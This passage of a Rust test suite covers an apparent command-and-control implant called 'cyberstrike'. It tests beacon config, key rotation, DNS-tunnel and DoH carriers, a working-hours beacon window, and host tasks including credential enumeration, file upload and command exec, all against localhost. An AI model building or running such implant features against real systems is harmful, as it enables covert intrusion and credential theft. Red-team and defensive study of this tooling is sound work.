use base64::Engine;
use prost::Message;

use crate::config::ImplantConfig;
use crate::pb;
use crate::serverkey;
use crate::wire;

fn b64(bytes: &[u8]) -> String {
    base64::engine::general_purpose::STANDARD.encode(bytes)
}

#[test]
fn config_parse_endpoints_and_keys() {
    let raw = serde_json::json!({
        "listener_id": "l-1",
        "server_url": "http://127.0.0.1:8080/",
        "implant_uuid": "imp-1",
        "key_id": "k1",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32]),
        "server_key_epoch": 3,
        "cold_root_public_key": b64(&[3u8; 32]),
        "sleep_sec": 0,
        "jitter_pct": 0,
        "kill_date_unix": 100,
        "endpoints": [
            {"url": "http://backup:8080/", "transport": "http", "priority": 2},
            {"url": "http://primary:8080/", "transport": "", "priority": 1},
            {"url": "ws://ignored:9000", "transport": "ws", "priority": 0}
        ]
    });
    let mut cfg: ImplantConfig = serde_json::from_value(raw).expect("config");
    cfg.config_path = String::new();
    // validate via load-independent helper: keys() checks base64 sizes
    let keys = cfg.keys().expect("keys");
    assert_eq!(keys.static_public.len(), 32);
    assert_eq!(keys.peer_static, [2u8; 32]);
    assert_eq!(keys.cold_root, Some([3u8; 32]));
    assert_eq!(cfg.peer_static_epoch(), 3);
    assert_eq!(cfg.effective_rekey_after_sec(), 21600);
    assert_eq!(cfg.effective_rekey_after_bytes(), 64 << 20);
    assert!(cfg.kill_date_reached(101));
    assert!(!cfg.kill_date_reached(100));
    assert_eq!(cfg.http_endpoints(), vec!["http://primary:8080".to_string(), "http://backup:8080".to_string()]);
    // Priority 0 is the ws endpoint; target_host now follows any carrier.
    assert_eq!(cfg.target_host().as_deref(), Some("ignored"));
}

#[test]
fn config_rejects_bad_key_length() {
    let raw = serde_json::json!({
        "implant_uuid": "imp-1", "server_url": "http://127.0.0.1:8080",
        "private_key": b64(&[1u8; 16]), "server_public_key": b64(&[2u8; 32])
    });
    let cfg: ImplantConfig = serde_json::from_value(raw).expect("config");
    assert!(cfg.keys().is_err());
}

#[test]
fn wire_bundle_round_trip_and_validation() {
    let payload = b"hello".to_vec();
    let frame = wire::make_frame(pb::FrameType::Task, pb::FramePriority::TaskResult, 2, "t-1", payload.clone());
    let bundle = pb::FrameBundle { version: wire::BUNDLE_VERSION, frames: vec![frame] };
    let raw = wire::encode_frame_bundle(&bundle).expect("encode");
    let decoded = wire::decode_frame_bundle(&raw).expect("decode");
    assert_eq!(decoded.version, 1);
    assert_eq!(decoded.frames.len(), 1);
    let h = decoded.frames[0].header.as_ref().unwrap();
    assert_eq!(h.r#type, pb::FrameType::Task as i32);
    assert_eq!(h.priority, pb::FramePriority::TaskResult as i32);
    assert_eq!(h.task_id, "t-1");
    assert_eq!(decoded.frames[0].payload, payload);

    let mut bad = bundle.clone();
    bad.version = 2;
    assert!(wire::encode_frame_bundle(&bad).is_err());
    let mut bad_type = bundle.clone();
    bad_type.frames[0].header.as_mut().unwrap().r#type = pb::FrameType::Unspecified as i32;
    assert!(wire::encode_frame_bundle(&bad_type).is_err());
    let mut bad_len = bundle;
    bad_len.frames[0].header.as_mut().unwrap().payload_size = 99;
    assert!(wire::encode_frame_bundle(&bad_len).is_err());
    assert!(wire::decode_frame_bundle(&[]).is_err());
    assert!(wire::decode_frame_bundle(b"garbage").is_err());
}

#[test]
fn serverkey_rotation_signature_verification() {
    use ed25519_dalek::{Signer, SigningKey};
    let signing = SigningKey::from_bytes(&[7u8; 32]);
    let cold_root = signing.verifying_key().to_bytes();
    let server_pub = [9u8; 32];
    let msg = serverkey::rotation_message(4, &server_pub);
    let expected = format!(
        "cyberstrike.server-key-rotation.v1\nepoch=4\npublic_key={}\n",
        b64(&server_pub)
    );
    assert_eq!(String::from_utf8(msg.clone()).unwrap(), expected);
    let sig = signing.sign(&msg).to_bytes();
    assert_eq!(serverkey::verify_rotation(&cold_root, 4, &server_pub, &sig).unwrap(), true);
    assert_eq!(serverkey::verify_rotation(&cold_root, 5, &server_pub, &sig).unwrap(), false);
    let mut tampered_pub = server_pub;
    tampered_pub[0] ^= 1;
    assert_eq!(serverkey::verify_rotation(&cold_root, 4, &tampered_pub, &sig).unwrap(), false);
    let mut bad_sig = sig;
    bad_sig[0] ^= 1;
    assert_eq!(serverkey::verify_rotation(&cold_root, 4, &server_pub, &bad_sig).unwrap(), false);
    assert_eq!(serverkey::verify_rotation(&cold_root, 0, &server_pub, &sig).unwrap(), false);
    let other = SigningKey::from_bytes(&[8u8; 32]).verifying_key().to_bytes();
    assert_eq!(serverkey::verify_rotation(&other, 4, &server_pub, &sig).unwrap(), false);
}

#[test]
fn noise_handshake_message_shape() {
    let priv_key = [1u8; 32];
    let pub_key = x25519_dalek::x25519(priv_key, x25519_dalek::X25519_BASEPOINT_BYTES);
    let peer = [2u8; 32];
    let mut init = crate::noise::Initiator::new(priv_key, pub_key, peer);
    // e(32) + encrypted static s(32+16) + encrypted payload(payload+16)
    let payload = b"checkin";
    let msg = init.write_message1(payload).unwrap();
    assert_eq!(msg.len(), 32 + 48 + payload.len() + 16);
    // deterministic shape check: short message2 rejected
    let err = init.read_message2(&[0u8; 10]).unwrap_err();
    assert!(err.to_string().contains("too short"));
}

#[test]
fn generated_protobuf_round_trip() {
    let mut c = pb::ControlMessage { body: None };
    c.body = Some(pb::control_message::Body::Heartbeat(pb::Heartbeat {
        session_id: "s-1".into(), sleep_sec: 5, jitter_pct: 10,
        sent_at: Some(crate::capability::now_timestamp()), agent_version: "v".into(),
    }));
    let raw = c.encode_to_vec();
    let decoded = pb::ControlMessage::decode(raw.as_slice()).unwrap();
    match decoded.body {
        Some(pb::control_message::Body::Heartbeat(hb)) => {
            assert_eq!(hb.session_id, "s-1");
            assert_eq!(hb.sleep_sec, 5);
        }
        other => panic!("unexpected body {:?}", other),
    }
    let dispatch = pb::TaskDispatch {
        task_id: "t-1".into(), capability_id: "linux.whoami".into(), capability_version: "0.1.0".into(),
        delivery_semantics: pb::DeliverySemantics::AtLeastOnce as i32,
        params: b"{}".to_vec(), params_type: "json".into(), deadline: None, cancellable: true, interactive_boost: false,
    };
    let dec = pb::TaskDispatch::decode(dispatch.encode_to_vec().as_slice()).unwrap();
    assert_eq!(dec.task_id, "t-1");
    assert_eq!(dec.capability_id, "linux.whoami");
}

#[tokio::test]
async fn capabilities_local_core() {
    use crate::capability::{execute, now_timestamp};
    let who = execute("linux.whoami", b"{}").await.expect("whoami");
    assert_eq!(who.payload_type, "cyberstrike.v1.WhoamiResult");
    let who_res = pb::WhoamiResult::decode(who.payload.as_slice()).unwrap();
    assert!(!who_res.username.is_empty());
    let sys = execute("linux.sysinfo", b"{}").await.expect("sysinfo");
    assert_eq!(sys.payload_type, "cyberstrike.v1.SysInfoResult");
    let sys_res = pb::SysInfoResult::decode(sys.payload.as_slice()).unwrap();
    assert_eq!(sys_res.arch, "amd64");
    let env = execute("linux.env", b"{}").await.expect("env");
    let env_res = pb::EnvResult::decode(env.payload.as_slice()).unwrap();
    assert!(env_res.vars.len() > 0);
    let net = execute("linux.netstat", b"{}").await.expect("netstat");
    assert_eq!(net.payload_type, "cyberstrike.v1.NetstatResult");
    let users = execute("linux.users", b"{}").await.expect("users");
    assert_eq!(users.payload_type, "cyberstrike.v1.LocalUsersResult");
    let cred = execute("linux.cred_enum", b"{}").await.expect("cred_enum");
    assert_eq!(cred.payload_type, "google.protobuf.Struct");
    let cron = execute("linux.cron", b"{}").await.expect("cron");
    assert_eq!(cron.payload_type, "google.protobuf.Struct");
    let groups = execute("linux.groups", b"{}").await.expect("groups");
    assert_eq!(groups.payload_type, "google.protobuf.Struct");
    let _ = now_timestamp();
}

#[tokio::test]
async fn capabilities_files_and_exec() {
    use crate::capability::execute;
    use std::time::{SystemTime, UNIX_EPOCH};
    let base = std::env::temp_dir().join(format!(
        "cs-rs-cap-{}-{}",
        std::process::id(),
        SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos()
    ));
    std::fs::create_dir_all(&base).unwrap();
    let file = base.join("sample.txt");
    let file_str = file.to_string_lossy().to_string();
    let base_str = base.to_string_lossy().to_string();
    let content = b"hello-rust-workhorse";
    let upload_params = serde_json::json!({"path": file_str, "data_base64": b64(content)}).to_string();
    let up = execute("linux.upload", upload_params.as_bytes()).await.expect("upload");
    assert_eq!(pb::FileUploadResult::decode(up.payload.as_slice()).unwrap().size_bytes, content.len() as u64);
    let cat = execute("linux.cat", serde_json::json!({"path": file_str, "max_bytes": 5}).to_string().as_bytes()).await.expect("cat");
    let cat_res = pb::FileContentResult::decode(cat.payload.as_slice()).unwrap();
    assert_eq!(cat_res.data, b"hello");
    assert!(cat_res.truncated);
    let hash = execute("linux.hash", serde_json::json!({"path": file_str}).to_string().as_bytes()).await.expect("hash");
    let hash_res = pb::FileHashResult::decode(hash.payload.as_slice()).unwrap();
    assert_eq!(hash_res.sha256.len(), 64);
    let stat = execute("linux.stat", serde_json::json!({"path": file_str}).to_string().as_bytes()).await.expect("stat");
    assert!(pb::FileStatResult::decode(stat.payload.as_slice()).unwrap().exists);
    let ls = execute("linux.ls", serde_json::json!({"path": base_str}).to_string().as_bytes()).await.expect("ls");
    assert!(!pb::DirectoryListingResult::decode(ls.payload.as_slice()).unwrap().entries.is_empty());
    let chunk = base.join("chunk.bin");
    let chunk_str = chunk.to_string_lossy().to_string();
    execute("linux.upload_chunk", serde_json::json!({"path": chunk_str, "offset": 0, "data_base64": b64(b"abc")}).to_string().as_bytes()).await.expect("chunk1");
    execute("linux.upload_chunk", serde_json::json!({"path": chunk_str, "offset": 3, "data_base64": b64(b"def")}).to_string().as_bytes()).await.expect("chunk2");
    assert_eq!(std::fs::read(&chunk).unwrap(), b"abcdef");
    let rm = execute("linux.rm", serde_json::json!({"path": chunk_str}).to_string().as_bytes()).await.expect("rm");
    assert!(pb::FileDeleteResult::decode(rm.payload.as_slice()).unwrap().existed);
    let rm_again = execute("linux.rm", serde_json::json!({"path": chunk_str}).to_string().as_bytes()).await.expect("rm2");
    assert!(!pb::FileDeleteResult::decode(rm_again.payload.as_slice()).unwrap().existed);
    // Root deletion refused.
    assert!(execute("linux.rm", br#"{"path":"/"}"#).await.is_err());
    // Exec explicit argv.
    #[cfg(windows)]
    let argv = serde_json::json!({"argv": ["cmd.exe", "/C", "echo", "hi-exec"], "timeout_sec": 10});
    #[cfg(not(windows))]
    let argv = serde_json::json!({"argv": ["/bin/echo", "hi-exec"], "timeout_sec": 10});
    let exec = execute("linux.exec", argv.to_string().as_bytes()).await.expect("exec");
    let exec_res = pb::ExecResult::decode(exec.payload.as_slice()).unwrap();
    assert_eq!(exec_res.exit_code, 0);
    assert!(exec_res.stdout.contains("hi-exec"));
    // Port check against a local listener.
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap().to_string();
    let pc = execute("linux.port_check", serde_json::json!({"target": addr, "timeout_ms": 1000}).to_string().as_bytes()).await.expect("port_check");
    assert_eq!(pc.payload_type, "google.protobuf.Struct");
    let mut bad_pc = execute("linux.port_check", b"{}").await;
    assert!(bad_pc.is_err());
    let mut bad_upload = execute("linux.cat", b"{}").await;
    assert!(bad_upload.is_err());
    let _ = &mut bad_pc;
    let _ = &mut bad_upload;
    // Invalid JSON params + unknown capability.
    assert!(execute("linux.whoami", b"not json").await.is_err());
    assert!(execute("no.such.cap", b"{}").await.is_err());
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn sha1_and_ws_accept_vectors() {
    let digest = crate::ws::ws_accept("dGhlIHNhbXBsZSBub25jZQ==");
    assert_eq!(digest, "s3pPLMBiTxaQ9kYGzzhZRbK+xOo=");
}

#[test]
fn dohwire_round_trip_and_rejects_malformed() {
    for payload in [Vec::new(), b"hello".to_vec(), vec![0xAB; 60017], vec![b'x'; 150000]] {
        let q = crate::dohwire::encode_query(&payload).expect("encode query");
        let (id, got) = crate::dohwire::decode_query(&q).expect("decode query");
        assert_eq!(got, payload);
        let resp = crate::dohwire::encode_response(id, &got).expect("encode response");
        let got_resp = crate::dohwire::decode_response(&resp).expect("decode response");
        assert_eq!(got_resp, payload);
    }
    assert!(crate::dohwire::decode_query(&[]).is_err());
    let mut q = crate::dohwire::encode_query(b"payload").unwrap();
    q[4..6].copy_from_slice(&2u16.to_be_bytes());
    assert!(crate::dohwire::decode_query(&q).is_err());
}

#[test]
fn dnstunnel_query_reply_and_validation() {
    let payload: Vec<u8> = (0..crate::dnstunnel::MAX_QUERY_CHUNK_BYTES).map(|i| (i * 7 + 3) as u8).collect();
    let msg = crate::dnstunnel::build_query(0xBEEF, 2, 5, false, &payload, "t.example.com").unwrap();
    assert!(msg.len() <= 512);
    let q = crate::dnstunnel::decode_query(&msg).unwrap();
    assert_eq!((q.mid, q.seq, q.total, q.fetch), (0xBEEF, 2, 5, false));
    assert_eq!(q.chunk, payload);
    assert_eq!(q.id, u16::from_be_bytes([msg[0], msg[1]]));

    let fetch = crate::dnstunnel::build_query(1, 3, 0, true, &[], "").unwrap();
    let fq = crate::dnstunnel::decode_query(&fetch).unwrap();
    assert!(fq.fetch && fq.mid == 1 && fq.seq == 3 && fq.total == 0);
    assert!(crate::dnstunnel::build_query(1, 0, 0, false, b"x", "cs").is_err());
    assert!(crate::dnstunnel::build_query(1, 1, 1, false, b"x", "cs").is_err());
    assert!(crate::dnstunnel::build_query(1, 0, 1, false, &vec![0u8; crate::dnstunnel::MAX_QUERY_CHUNK_BYTES + 1], "cs").is_err());
    assert!(crate::dnstunnel::normalize_suffix("bad domain!").is_err());
    assert_eq!(crate::dnstunnel::normalize_suffix("t.example.com.").unwrap(), "t.example.com");

    let chunk = vec![0xABu8; crate::dnstunnel::MAX_REPLY_CHUNK_BYTES];
    let resp = crate::dnstunnel::encode_response(&msg, 0xBEEF, 3, 1, 0, &chunk, 0).unwrap();
    let r = crate::dnstunnel::decode_response(&resp).unwrap();
    assert_eq!((r.mid, r.total, r.seq, r.status), (0xBEEF, 3, 1, 0));
    assert!(!r.ack && !r.truncated);
    assert_eq!(r.chunk, chunk);
    let ack = crate::dnstunnel::encode_response(&msg, 0xBEEF, 0, 0, 0, &[], 0).unwrap();
    let ar = crate::dnstunnel::decode_response(&ack).unwrap();
    assert!(ar.ack && ar.mid == 0);
    // Non-TXT QTYPE is rejected as not a tunnel query.
    let mut bad = msg.clone();
    let n = bad.len();
    bad[n - 4..n - 2].copy_from_slice(&1u16.to_be_bytes());
    assert_eq!(crate::dnstunnel::decode_query(&bad).unwrap_err(), "dnstunnel: not a tunnel query");
}

#[test]
fn endpoint_transport_derivation_and_sorting() {
    let raw = serde_json::json!({
        "listener_id": "l", "implant_uuid": "i", "key_id": "k",
        "private_key": b64(&[1u8; 32]), "server_public_key": b64(&[2u8; 32]),
        "server_url": "http://127.0.0.1:8080",
        "endpoints": [
            {"url": "dns://127.0.0.1:5353/t.test", "priority": 5},
            {"url": "wss://host/ws", "priority": 1},
            {"url": "tcp://127.0.0.1:7447", "priority": 2},
            {"url": "dohs://resolver/dns-query", "priority": 3},
            {"url": "http://127.0.0.1:8080/", "transport": "http", "priority": 4}
        ]
    });
    let cfg: ImplantConfig = serde_json::from_value(raw).unwrap();
    let eps = cfg.endpoint_states();
    let summary: Vec<(String, String)> = eps.into_iter().map(|e| (e.transport, e.url)).collect();
    assert_eq!(
        summary,
        vec![
            ("ws".to_string(), "wss://host/ws".to_string()),
            ("tcp".to_string(), "tcp://127.0.0.1:7447".to_string()),
            ("doh".to_string(), "dohs://resolver/dns-query".to_string()),
            ("http".to_string(), "http://127.0.0.1:8080".to_string()),
            ("dns".to_string(), "dns://127.0.0.1:5353/t.test".to_string()),
        ]
    );
    assert_eq!(cfg.http_endpoints(), vec!["http://127.0.0.1:8080".to_string()]);
}

#[test]
fn tls_fingerprint_validation_and_config() {
    let valid = serde_json::json!({
        "alpn": ["http/1.1"], "min_version": "1.2", "max_version": "1.3",
        "cipher_suites": ["TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256"],
        "curves": ["X25519", "P-256"], "server_name": "sni.example", "disable_session_tickets": true
    });
    let cfg = crate::tls::TlsFingerprintConfig::parse_option(&Some(valid)).unwrap().unwrap();
    assert_eq!(cfg.effective_server_name("fallback"), "sni.example");
    let built = crate::tls::build_client_config(Some(&cfg), &[]).unwrap();
    assert_eq!(built.alpn_protocols, vec![b"http/1.1".to_vec()]);
    assert_eq!(built.crypto_provider().cipher_suites.len(), 1);

    for bad in [
        serde_json::json!({"bogus": 1}),
        serde_json::json!({"min_version": "1.0"}),
        serde_json::json!({"cipher_suites": ["NOT_A_CIPHER"]}),
        serde_json::json!({"curves": ["P-521"]}),
        serde_json::json!({"alpn": ["a", "a"]}),
    ] {
        assert!(crate::tls::TlsFingerprintConfig::parse_option(&Some(bad)).is_err());
    }
    assert!(crate::tls::TlsFingerprintConfig::parse_option(&None).unwrap().is_none());
}

#[test]
fn proxy_url_validation_and_split() {
    assert!(crate::proxy::ProxyConfig::parse("http://user:pass@127.0.0.1:8080").is_ok());
    assert!(crate::proxy::ProxyConfig::parse("socks5h://127.0.0.1:1080").is_ok());
    assert!(crate::proxy::ProxyConfig::parse("socks4://127.0.0.1:1080").is_err());
    assert!(crate::proxy::ProxyConfig::parse("http://127.0.0.1").is_err());
    assert_eq!(crate::proxy::split_host_port("127.0.0.1:8080").unwrap(), ("127.0.0.1".into(), 8080));
    assert_eq!(crate::proxy::split_host_port("[::1]:443").unwrap(), ("::1".into(), 443));
    assert!(crate::proxy::split_host_port("nope").is_err());
}

#[test]
fn heartbeat_window_parse_active_and_next_start() {
    use chrono::{Datelike, TimeZone, Timelike, Utc};
    let w = crate::hbpolicy::parse_window("  Mon-Fri  09:00-19:00  Asia/Shanghai ").unwrap().unwrap();
    assert_eq!(w.as_str(), "Mon-Fri 09:00-19:00 Asia/Shanghai");
    let local = |y, mo, d, h, mi| chrono_tz::Asia::Shanghai.with_ymd_and_hms(y, mo, d, h, mi, 0).unwrap().with_timezone(&Utc);
    assert!(w.active(local(2026, 12, 30, 9, 0))); // Wednesday
    assert!(w.active(local(2026, 12, 30, 18, 59)));
    assert!(!w.active(local(2026, 12, 30, 19, 0)));
    assert!(!w.active(local(2026, 12, 27, 10, 0))); // Sunday
    // Monday 2026-01-05 09:30 local; previous Friday evening.
    let fri = local(2026, 1, 2, 20, 0);
    let next = w.next_start(fri).with_timezone(&chrono_tz::Asia::Shanghai);
    assert_eq!((next.day(), next.hour(), next.minute()), (5, 9, 0));
    assert_eq!(w.off_window_gap(fri), (w.next_start(fri) - fri).to_std().unwrap());

    let always = crate::hbpolicy::parse_window("* 00:00-24:00 UTC").unwrap().unwrap();
    let utc = Utc.with_ymd_and_hms(2026, 1, 1, 12, 0, 0).unwrap();
    assert!(always.active(utc));
    assert_eq!(always.off_window_gap(utc), std::time::Duration::ZERO);
    assert!(crate::hbpolicy::parse_window("").unwrap().is_none());
    for bad in ["Mon 09:00-10:00 No/Such_Zone", "Fri-Mon 09:00-10:00 UTC", "Mon 19:00-08:00 UTC", "Mon 09:00"] {
        assert!(crate::hbpolicy::parse_window(bad).is_err(), "bad spec accepted: {bad}");
    }
}

#[test]
fn task_start_limiter_and_telemetry_frame() {
    use std::time::{Duration, Instant};
    let mut lim = crate::ratelimit::TaskStartLimiter::new();
    lim.set(60); // 1 per second, burst 1
    let t0 = Instant::now();
    assert!(lim.allow(t0).0);
    let (ok, wait) = lim.allow(t0);
    assert!(!ok);
    assert!(wait >= Duration::from_millis(900) && wait <= Duration::from_millis(1100), "wait={wait:?}");
    assert!(lim.allow(t0 + Duration::from_secs(1)).0);
    let mut unlimited = crate::ratelimit::TaskStartLimiter::new();
    assert!(unlimited.allow(t0).0 && unlimited.allow(t0).0);
    let _ = (Duration::ZERO,);
    let snap = crate::telemetry::TelemetrySnapshot {
        uptime_sec: 5, sleep_sec: 1, jitter_pct: 10, key_epoch: 2, poll_count: 3,
        tasks_completed: 4, tasks_failed: 1, tasks_running: 1, tasks_queued: 0,
        blob_pending: false, pivots_active: 0, traffic_blob_kbps: None,
        traffic_tasks_per_min: Some(30), interactive_boost: true,
    };
    let frame = crate::telemetry::build_telemetry_frame(&snap).unwrap();
    let h = frame.header.unwrap();
    assert_eq!(h.r#type, pb::FrameType::Telemetry as i32);
    assert_ne!(h.priority, pb::FramePriority::Unspecified as i32);
    let v: serde_json::Value = serde_json::from_slice(&frame.payload).unwrap();
    assert_eq!(v["poll_count"], 3);
    assert_eq!(v["traffic_tasks_per_min"], 30);
    assert!(v.get("traffic_blob_kbps").is_none());
    assert_eq!(v["interactive_boost"], true);
}

#[tokio::test]
async fn ws_client_against_fake_gateway() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let srv = tokio::spawn(async move {
        let (mut sock, _) = listener.accept().await.unwrap();
        let mut req = Vec::new();
        let mut b = [0u8; 1];
        loop {
            sock.read_exact(&mut b).await.unwrap();
            req.push(b[0]);
            if req.len() >= 4 && &req[req.len() - 4..] == b"\r\n\r\n" {
                break;
            }
        }
        let text = String::from_utf8_lossy(&req);
        let key = text
            .lines()
            .find_map(|l| l.split_once(':').filter(|(k, _)| k.eq_ignore_ascii_case("sec-websocket-key")).map(|(_, v)| v.trim().to_string()))
            .unwrap();
        let accept = crate::ws::ws_accept(&key);
        let resp = format!("HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: {accept}\r\n\r\n");
        sock.write_all(resp.as_bytes()).await.unwrap();
        // Read one masked binary frame.
        let mut hdr = [0u8; 2];
        sock.read_exact(&mut hdr).await.unwrap();
        assert_eq!(hdr[0] & 0x0f, 2);
        let n = (hdr[1] & 0x7f) as usize;
        assert_ne!(hdr[1] & 0x80, 0);
        let mut mask = [0u8; 4];
        sock.read_exact(&mut mask).await.unwrap();
        let mut payload = vec![0u8; n];
        sock.read_exact(&mut payload).await.unwrap();
        for (i, b) in payload.iter_mut().enumerate() {
            *b ^= mask[i % 4];
        }
        assert_eq!(payload[0], 2);
        // Ping then reply binary frame.
        sock.write_all(&[0x89, 2, b'h', b'i']).await.unwrap();
        let mut pong = [0u8; 8];
        sock.read_exact(&mut pong).await.unwrap();
        assert_eq!(pong[0] & 0x0f, 0xa);
        let mut reply = vec![0u8; 1 + 8];
        reply[0] = 0;
        reply[1..].copy_from_slice(b"ws-reply");
        let mut frame = vec![0x82, reply.len() as u8];
        frame.extend_from_slice(&reply);
        sock.write_all(&frame).await.unwrap();
    });
    let mut client = crate::ws::WsClient::connect(&format!("ws://{addr}/v1/ws"), &[], None, None)
        .await
        .expect("ws connect");
    let out = client.exchange_raw(&[2, 0, 1, b'x', b'y']).await.unwrap();
    let (body, status, _) = crate::ws::decode_gateway_reply(&out);
    assert_eq!(status, 200);
    assert_eq!(body, b"ws-reply");
    srv.await.unwrap();
}

#[tokio::test]
async fn tcp_carrier_round_trip() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let srv = tokio::spawn(async move {
        let (mut sock, _) = listener.accept().await.unwrap();
        let mut hdr = [0u8; 4];
        sock.read_exact(&mut hdr).await.unwrap();
        let n = u32::from_be_bytes(hdr) as usize;
        let mut frame = vec![0u8; n];
        sock.read_exact(&mut frame).await.unwrap();
        assert_eq!(frame[0], 2); // poll action frame with transport id
        let target = &frame[1..];
        let tlen = u16::from_be_bytes([target[0], target[1]]) as usize;
        assert_eq!(&target[2..2 + tlen], b"tid-1");
        let reply = [&[0u8][..], b"tcp-reply"].concat();
        sock.write_all(&(reply.len() as u32).to_be_bytes()).await.unwrap();
        sock.write_all(&reply).await.unwrap();
    });
    let http = reqwest::Client::new();
    let mut carrier = crate::carrier::CarrierState::new(None, None);
    let ep = crate::config::EndpointState {
        url: format!("tcp://{addr}"),
        transport: "tcp".into(),
        priority: 0,
    };
    let (body, status) = carrier
        .post(&http, &ep, "/v1/poll", b"poll-body".to_vec(), Some("tid-1"), None)
        .await
        .expect("tcp carrier");
    assert_eq!(status, 200);
    assert_eq!(body, b"tcp-reply");
    srv.await.unwrap();
}

#[tokio::test]
async fn dns_carrier_udp_multi_chunk_reply_and_fetch() {
    use std::collections::HashMap;
    use std::sync::{Arc, Mutex};
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let reply_body = vec![b'R'; 600];
    let expected = reply_body.clone();
    let udp = tokio::net::UdpSocket::bind("127.0.0.1:0").await.unwrap();
    let port = udp.local_addr().unwrap().port();
    let state: Arc<Mutex<(HashMap<u16, Vec<Vec<u8>>>, HashMap<u16, Vec<Vec<u8>>>)>> =
        Arc::new(Mutex::new((HashMap::new(), HashMap::new())));
    let st = state.clone();
    tokio::spawn(async move {
        let mut buf = vec![0u8; 4096];
        loop {
            let Ok((n, peer)) = udp.recv_from(&mut buf).await else { break };
            let query = &buf[..n];
            let Ok(q) = crate::dnstunnel::decode_query(query) else { continue };
            let resp = if q.fetch {
                let guard = st.lock().unwrap();
                let chunks = guard.1.get(&q.mid).cloned().unwrap_or_default();
                let chunk = chunks.get(q.seq as usize).cloned().unwrap_or_default();
                crate::dnstunnel::encode_response(query, q.mid, chunks.len() as u16, q.seq, 0, &chunk, 0).unwrap()
            } else {
                let mut guard = st.lock().unwrap();
                let entry = guard.0.entry(q.mid).or_default();
                while entry.len() <= q.seq as usize {
                    entry.push(Vec::new());
                }
                entry[q.seq as usize] = q.chunk.clone();
                if (q.seq as usize) + 1 < q.total as usize {
                    crate::dnstunnel::encode_response(query, q.mid, 0, 0, 0, &[], 0).unwrap()
                } else {
                    let full: Vec<u8> = entry.concat();
                    let mut payload = vec![0u8]; // gateway status OK
                    payload.extend_from_slice(&reply_body);
                    let chunks = crate::dnstunnel::split_chunks(&payload, crate::dnstunnel::MAX_REPLY_CHUNK_BYTES);
                    let total = chunks.len() as u16;
                    let first = chunks[0].clone();
                    guard.1.insert(q.mid, chunks);
                    // correct action frame length handling by client expects assembled full frame
                    let _ = &full;
                    crate::dnstunnel::encode_response(query, q.mid, total, 0, 0, &first, 0).unwrap()
                }
            };
            let _ = udp.send_to(&resp, peer).await;
        }
    });
    let _ = tokio::net::TcpListener::bind(format!("127.0.0.1:{port}")).await;
    let http = reqwest::Client::new();
    let mut carrier = crate::carrier::CarrierState::new(None, None);
    let ep = crate::config::EndpointState {
        url: format!("dns://127.0.0.1:{port}/t.example.test"),
        transport: "dns".into(),
        priority: 0,
    };
    let body = vec![b'Q'; 200]; // needs multiple query chunks (>105 bytes)
    let (out, status) = carrier
        .post(&http, &ep, "/v1/poll", body, Some("tid-dns"), None)
        .await
        .expect("dns carrier");
    assert_eq!(status, 200);
    assert_eq!(out, expected);
}

#[tokio::test]
async fn http_connect_and_socks5_proxy_dialers() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    // Echo target.
    let target_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let target_addr = target_listener.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = target_listener.accept().await else { break };
            tokio::spawn(async move {
                let mut buf = [0u8; 256];
                loop {
                    let Ok(n) = s.read(&mut buf).await else { break };
                    if n == 0 { break; }
                    if s.write_all(&buf[..n]).await.is_err() { break; }
                }
            });
        }
    });

    // HTTP CONNECT proxy requiring Basic user:pass.
    let http_proxy = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let http_proxy_addr = http_proxy.local_addr().unwrap();
    tokio::spawn(async move {
        let (mut sock, _) = http_proxy.accept().await.unwrap();
        let mut head = Vec::new();
        let mut b = [0u8; 1];
        loop {
            sock.read_exact(&mut b).await.unwrap();
            head.push(b[0]);
            if head.len() >= 4 && &head[head.len() - 4..] == b"\r\n\r\n" { break; }
        }
        let text = String::from_utf8_lossy(&head).to_string();
        assert!(text.starts_with(&format!("CONNECT {target_addr} HTTP/1.1")));
        let want_auth = format!("Basic {}", base64::engine::general_purpose::STANDARD.encode("user:pass"));
        assert!(text.to_ascii_lowercase().contains(&format!("proxy-authorization: {}", want_auth.to_ascii_lowercase())));
        let mut dst = tokio::net::TcpStream::connect(target_addr).await.unwrap();
        sock.write_all(b"HTTP/1.1 200 Connection Established\r\n\r\n").await.unwrap();
        let _ = tokio::io::copy_bidirectional(&mut sock, &mut dst).await;
    });
    let proxy = crate::proxy::ProxyConfig::parse(&format!("http://user:pass@{http_proxy_addr}")).unwrap();
    let mut stream = crate::proxy::dial_stream(&target_addr.to_string(), false, None, Some(&proxy)).await.unwrap();
    stream.write_all(b"http-proxy-echo").await.unwrap();
    let mut buf = [0u8; 15];
    stream.read_exact(&mut buf).await.unwrap();
    assert_eq!(&buf, b"http-proxy-echo");

    // SOCKS5 proxy with username/password auth and domain/IP target.
    let socks_proxy = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let socks_proxy_addr = socks_proxy.local_addr().unwrap();
    tokio::spawn(async move {
        let (mut sock, _) = socks_proxy.accept().await.unwrap();
        let mut greet = [0u8; 2];
        sock.read_exact(&mut greet).await.unwrap();
        assert_eq!(greet[0], 5);
        let mut methods = vec![0u8; greet[1] as usize];
        sock.read_exact(&mut methods).await.unwrap();
        assert!(methods.contains(&2));
        sock.write_all(&[5, 2]).await.unwrap();
        let mut ah = [0u8; 2];
        sock.read_exact(&mut ah).await.unwrap();
        let mut u = vec![0u8; ah[1] as usize];
        sock.read_exact(&mut u).await.unwrap();
        let mut pl = [0u8; 1];
        sock.read_exact(&mut pl).await.unwrap();
        let mut p = vec![0u8; pl[0] as usize];
        sock.read_exact(&mut p).await.unwrap();
